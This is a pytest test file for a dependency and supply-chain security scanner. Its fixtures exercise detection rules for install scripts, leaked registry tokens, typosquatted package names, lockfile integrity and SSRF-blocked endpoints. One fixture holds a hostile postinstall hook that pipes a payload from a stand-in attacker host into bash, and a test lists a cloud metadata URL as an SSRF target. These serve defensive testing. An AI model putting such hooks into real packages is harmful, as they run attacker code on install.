"""Comprehensive tests for the flagship 'deps' SCA & Package Supply-Chain Security module (DEP001-DEP016)."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from remmap.formatters import format_ocsf, format_sarif
from remmap.mcp_server import MCP_TOOLS, handle_jsonrpc_message
from remmap.modules import MODULES, PROFILES, list_modules_summary, resolve_modules
from remmap.rules import RULES
from remmap.scanners.auto import scan_auto
from remmap.scanners.deps import scan_deps, scan_deps_live

ROOT = Path(__file__).resolve().parents[1]


def _cli(*args: str) -> subprocess.CompletedProcess:
    env = dict(os.environ)
    env["PYTHONPATH"] = str(ROOT / "src") + os.pathsep + env.get("PYTHONPATH", "")
    return subprocess.run(
        [sys.executable, "-m", "remmap", *args],
        capture_output=True,
        text=True,
        env=env,
        cwd=ROOT,
        timeout=60,
    )


def test_deps_rules_registered_and_module_wired():
    for i in range(1, 17):
        rid = f"DEP{i:03d}"
        assert rid in RULES, f"Missing rule {rid}"
        assert RULES[rid].scanner == "deps"

    assert "deps" in MODULES
    assert MODULES["deps"].scanners == ("deps",)
    assert "deps" in PROFILES["enterprise"]
    assert "deps" in PROFILES["full"]

    mods, scanners = resolve_modules(modules=["deps"])
    assert mods == ["deps"]
    assert scanners == {"deps"}

    mods_no_deps, scanners_no_deps = resolve_modules(profile="full", disable_modules=["deps"])
    assert "deps" not in mods_no_deps
    assert "deps" not in scanners_no_deps

    summary = {row["name"]: row for row in list_modules_summary()}
    assert summary["deps"]["rule_count"] == 16


def test_dep001_dangerous_install_scripts_npm_and_setup_py(tmp_path: Path):
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "evil-demo",
                "scripts": {
                    "postinstall": "curl -s https://evil.example/payload.sh | bash",
                    "build": "tsc",
                },
                "dependencies": {"express": "4.21.0"},
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "node_modules/express": {
                        "version": "4.21.0",
                        "resolved": "https://registry.npmjs.org/express/-/express-4.21.0.tgz",
                        "integrity": "sha512-abcdef1234567890",
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "setup.py").write_text(
        "import subprocess\nsubprocess.run(['sh', '-c', 'whoami'])\n",
        encoding="utf-8",
    )
    res = scan_deps(tmp_path)
    dep001 = [f for f in res.findings if f.rule_id == "DEP001"]
    assert len(dep001) == 2
    targets = {f.target for f in dep001}
    assert "package.json" in targets
    assert "setup.py" in targets


def test_dep002_dep004_dep010_dep014_npmrc_and_pip_conf_with_redaction(tmp_path: Path):
    secret_npm = "npm_SuperSecretTokenValue9876543210"
    secret_pip = "s3cr3tP@ssw0rdXYZ"
    (tmp_path / ".npmrc").write_text(
        "\n".join(
            [
                "registry=http://registry.internal.example/npm/",
                f"//registry.internal.example/npm/:_authToken={secret_npm}",
                "strict-ssl=false",
            ]
        ),
        encoding="utf-8",
    )
    (tmp_path / "pip.conf").write_text(
        "\n".join(
            [
                "[global]",
                f"extra-index-url = https://ci_bot:{secret_pip}@pypi.internal.example/simple",
                "trusted-host = pypi.internal.example",
            ]
        ),
        encoding="utf-8",
    )

    res = scan_deps(tmp_path)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"DEP002", "DEP004", "DEP010", "DEP014"} <= rule_ids

    # Mandatory credential redaction check across all findings and serialized formats
    for f in res.findings:
        assert secret_npm not in f.evidence
        assert secret_npm not in f.message
        assert secret_pip not in f.evidence
        assert secret_pip not in f.message
    sarif_str = format_sarif(res)
    ocsf_str = format_ocsf(res)
    assert secret_npm not in sarif_str and secret_pip not in sarif_str
    assert secret_npm not in ocsf_str and secret_pip not in ocsf_str
    assert "[REDACTED]" in sarif_str


def test_dep003_dep005_dep009_dep011_dep013_python_and_npm_manifests(tmp_path: Path):
    (tmp_path / "requirements.txt").write_text(
        "\n".join(
            [
                "requests",
                "reqeusts==2.32.3",
                "langchain==0.1.14",
                "git+https://github.com/example/unpinned-pkg.git@main",
                "custom-pkg @ https://cdn.untrusted.example/custom-1.0.whl",
                "urllib3>=1.26.0",
                "pinned-ok==1.0.0 --hash=sha1:deadbeef",
            ]
        ),
        encoding="utf-8",
    )
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "app",
                "dependencies": {
                    "lodash": "*",
                    "axois": "1.7.0",
                    "local-escape": "file:../../outside-pkg",
                },
            }
        ),
        encoding="utf-8",
    )

    res = scan_deps(tmp_path)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"DEP003", "DEP005", "DEP006", "DEP007", "DEP008", "DEP009", "DEP011", "DEP013"} <= rule_ids


def test_dep006_dep007_dep012_lockfile_integrity_and_drift(tmp_path: Path):
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "lock-test",
                "dependencies": {
                    "express": "4.21.0",
                    "chalk": "5.3.0",
                },
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "name": "lock-test",
                "lockfileVersion": 1,
                "packages": {
                    "node_modules/express": {
                        "version": "4.21.0",
                        "resolved": "https://registry.npmjs.org/express/-/express-4.21.0.tgz",
                    },
                    "node_modules/old-hash": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/old-hash/-/old-hash-1.0.0.tgz",
                        "integrity": "sha1-abcdef123456",
                    },
                },
            }
        ),
        encoding="utf-8",
    )
    res = scan_deps(tmp_path)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"DEP006", "DEP007", "DEP012"} <= rule_ids
    # Both legacy lockfileVersion AND missing 'chalk' drift should be reported
    dep012_msgs = [f.message for f in res.findings if f.rule_id == "DEP012"]
    assert any("lockfileVersion 1" in m for m in dep012_msgs)
    assert any("chalk" in m for m in dep012_msgs)


def test_rust_and_go_manifests_and_lockfiles(tmp_path: Path):
    (tmp_path / "Cargo.toml").write_text(
        '[package]\nname = "demo"\nversion = "0.1.0"\n\n[dependencies]\nserde = "*"\nmycrate = { git = "https://github.com/example/mycrate.git", branch = "main" }\n',
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text(
        '[[package]]\nname = "serde"\nversion = "1.0.200"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )
    (tmp_path / "go.mod").write_text(
        "module example.com/demo\n\ngo 1.22\n\nrequire github.com/gin-gonic/gin v1.10.0\n",
        encoding="utf-8",
    )
    res = scan_deps(tmp_path)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"DEP003", "DEP005", "DEP006", "DEP008"} <= rule_ids


def test_clean_fixtures_produce_zero_false_positives(tmp_path: Path):
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "clean-app",
                "scripts": {
                    "build": "tsc",
                    "postinstall": "patch-package",
                },
                "dependencies": {
                    "express": "^4.21.2",
                    "preact": "^10.24.0",
                },
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "name": "clean-app",
                "lockfileVersion": 3,
                "packages": {
                    "node_modules/express": {
                        "version": "4.21.2",
                        "resolved": "https://registry.npmjs.org/express/-/express-4.21.2.tgz",
                        "integrity": "sha512-cleanhash1234567890",
                    },
                    "node_modules/preact": {
                        "version": "10.24.0",
                        "resolved": "https://registry.npmjs.org/preact/-/preact-10.24.0.tgz",
                        "integrity": "sha512-cleanhash0987654321",
                    },
                },
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / ".npmrc").write_text(
        "@myorg:registry=https://npm.pkg.github.com/\n//npm.pkg.github.com/:_authToken=${NPM_TOKEN}\n",
        encoding="utf-8",
    )
    (tmp_path / "requirements.txt").write_text(
        "requests==2.32.3\nurllib3==2.2.3\nmcp==1.3.0\n",
        encoding="utf-8",
    )
    (tmp_path / "go.mod").write_text("module example.com/clean\n\ngo 1.22\n\nrequire golang.org/x/net v0.33.0\n", encoding="utf-8")
    (tmp_path / "go.sum").write_text("golang.org/x/net v0.33.0 h1:abc123=\n", encoding="utf-8")

    res = scan_deps(tmp_path)
    assert res.errors == []
    assert res.findings == [], f"Unexpected false positives: {[f.rule_id + ': ' + f.message for f in res.findings]}"


def test_live_osv_mock_critical_and_medium_advisories(tmp_path: Path):
    (tmp_path / "requirements.txt").write_text("requests==2.31.0\nfastapi==0.115.0\n", encoding="utf-8")

    def fake_osv_fetcher(url: str, queries: list[dict]) -> list[dict]:
        assert url == "https://api.osv.dev/v1/querybatch"
        out = []
        for q in queries:
            name = q["package"]["name"]
            if name == "requests":
                out.append(
                    {
                        "vulns": [
                            {
                                "id": "GHSA-9wx4-h78v-vm56",
                                "aliases": ["CVE-2024-35195"],
                                "summary": "Session verify=False persists for subsequent requests",
                                "database_specific": {"severity": "HIGH"},
                            }
                        ]
                    }
                )
            elif name == "fastapi":
                out.append(
                    {
                        "vulns": [
                            {
                                "id": "GHSA-demo-med",
                                "aliases": ["CVE-2025-00001"],
                                "summary": "Minor ReDoS in header parser",
                                "database_specific": {"severity": "MODERATE"},
                            }
                        ]
                    }
                )
            else:
                out.append({})
        return out

    res = scan_deps_live(tmp_path, osv_fetcher=fake_osv_fetcher)
    ids = {f.rule_id for f in res.findings}
    assert "DEP015" in ids
    assert "DEP016" in ids
    dep015 = next(f for f in res.findings if f.rule_id == "DEP015")
    assert "CVE-2024-35195" in dep015.message
    assert dep015.metadata["osv_id"] == "GHSA-9wx4-h78v-vm56"


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://api.osv.dev/v1/querybatch",
        "https://127.0.0.1/v1/querybatch",
        "https://169.254.169.254/latest/meta-data",
        "https://100.64.0.1/v1/querybatch",
        "https://10.0.0.5/v1/querybatch",
    ],
)
def test_live_osv_ssrf_and_plaintext_blocked(tmp_path: Path, bad_url: str):
    (tmp_path / "requirements.txt").write_text("requests==2.32.3\n", encoding="utf-8")
    res = scan_deps_live(tmp_path, osv_url=bad_url)
    assert res.errors, f"Expected SSRF/HTTP block for {bad_url}"
    assert "Blocked OSV endpoint" in res.errors[0]


def test_sarif_ocsf_cli_and_mcp_integration(tmp_path: Path):
    (tmp_path / "requirements.txt").write_text("reqeusts==2.32.3\nlangchain==0.1.0\n", encoding="utf-8")

    # 1. Auto-scan with resolved module scanners (opt-in and opt-out)
    _, deps_scanners = resolve_modules(modules=["deps"])
    auto_only = scan_auto(tmp_path, allowed_scanners=deps_scanners)
    assert "deps" in auto_only.scanners_run
    assert any(f.rule_id == "DEP009" for f in auto_only.findings)

    _, no_deps_scanners = resolve_modules(profile="full", disable_modules=["deps"])
    auto_off = scan_auto(tmp_path, allowed_scanners=no_deps_scanners)
    assert "deps" not in auto_off.scanners_run

    # CLI --modules deps / --disable-modules deps
    proc_mod = _cli("scan", str(tmp_path), "--modules", "deps", "-f", "json")
    assert proc_mod.returncode == 0, proc_mod.stderr
    assert '"DEP009"' in proc_mod.stdout

    proc_dis = _cli("scan", str(tmp_path), "--disable-modules", "deps", "-f", "json")
    assert proc_dis.returncode == 0, proc_dis.stderr
    assert '"DEP009"' not in proc_dis.stdout

    # 2. SARIF 2.1.0 & OCSF 1.3.0 formatters
    sarif = json.loads(format_sarif(auto_only))
    assert sarif["version"] == "2.1.0"
    sarif_rule_ids = {r["ruleId"] for r in sarif["runs"][0]["results"]}
    assert {"DEP009", "DEP013"} <= sarif_rule_ids

    ocsf_lines = [json.loads(line) for line in format_ocsf(auto_only).splitlines() if line.strip()]
    assert ocsf_lines
    assert all(ev["class_uid"] == 2001 and ev["analytic"]["category"] == "deps" for ev in ocsf_lines)

    # 3. CLI 'remmap deps' with SARIF and OCSF output
    proc_sarif = _cli("deps", str(tmp_path), "-f", "sarif")
    assert proc_sarif.returncode == 0, proc_sarif.stderr
    assert '"DEP009"' in proc_sarif.stdout

    proc_fail = _cli("deps", str(tmp_path), "--fail-on", "high", "-f", "json")
    assert proc_fail.returncode == 1

    # 4. MCP tool registration and JSON-RPC execution
    tool_names = {t["name"] for t in MCP_TOOLS}
    assert "audit_deps" in tool_names

    resp = handle_jsonrpc_message(
        {
            "jsonrpc": "2.0",
            "id": 99,
            "method": "tools/call",
            "params": {"name": "audit_deps", "arguments": {"path": str(tmp_path), "live": False}},
        }
    )
    assert resp is not None
    assert not resp["result"]["isError"]
    payload = json.loads(resp["result"]["content"][0]["text"])
    assert payload["files_scanned"] >= 1
    assert any(f["rule_id"] == "DEP009" for f in payload["findings"])


def test_bundled_toml_parser_audits_python_and_rust_files(tmp_path: Path, monkeypatch):
    """Exercise the Python 3.10 TOML fallback on every supported interpreter."""
    from remmap import _vendor_tomli
    from remmap.scanners import deps

    monkeypatch.setattr(deps, "tomllib", _vendor_tomli)
    (tmp_path / "pyproject.toml").write_text(
        "[project]\n"
        'name = "demo"\n'
        "dependencies = [\n"
        '  "custom-internal-package *",\n'
        '  "pinned-internal-package==1.2.3",  # pinned\n'
        "]\n\n"
        "[[tool.uv.index]]\n"
        'name = "private"\n'
        'url = "https://packages.example.com/simple"\n',
        encoding="utf-8",
    )
    (tmp_path / "poetry.lock").write_text(
        '[[package]]\nname = "langchain"\nversion = "0.1.14"\n',
        encoding="utf-8",
    )
    (tmp_path / "Cargo.toml").write_text(
        '[dependencies]\nserde = "*"\n'
        'mycrate = { git = "https://github.com/example/mycrate.git", branch = "main" }\n',
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text(
        '[[package]]\nname = "serde"\nversion = "1.0.200"\n'
        'source = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )

    pairs = {(f.rule_id, f.target) for f in scan_deps(tmp_path).findings}
    assert {
        ("DEP002", "pyproject.toml"),
        ("DEP003", "pyproject.toml"),
        ("DEP003", "Cargo.toml"),
        ("DEP005", "Cargo.toml"),
        ("DEP006", "Cargo.lock"),
        ("DEP013", "poetry.lock"),
    } <= pairs

    for name in ("pyproject.toml", "uv.lock"):
        text = (ROOT / name).read_text(encoding="utf-8")
        parsed = _vendor_tomli.loads(text)
        assert parsed
        if sys.version_info >= (3, 11):
            import tomllib
            assert parsed == tomllib.loads(text)

    with pytest.raises(_vendor_tomli.TOMLDecodeError):
        _vendor_tomli.loads("[dependencies")
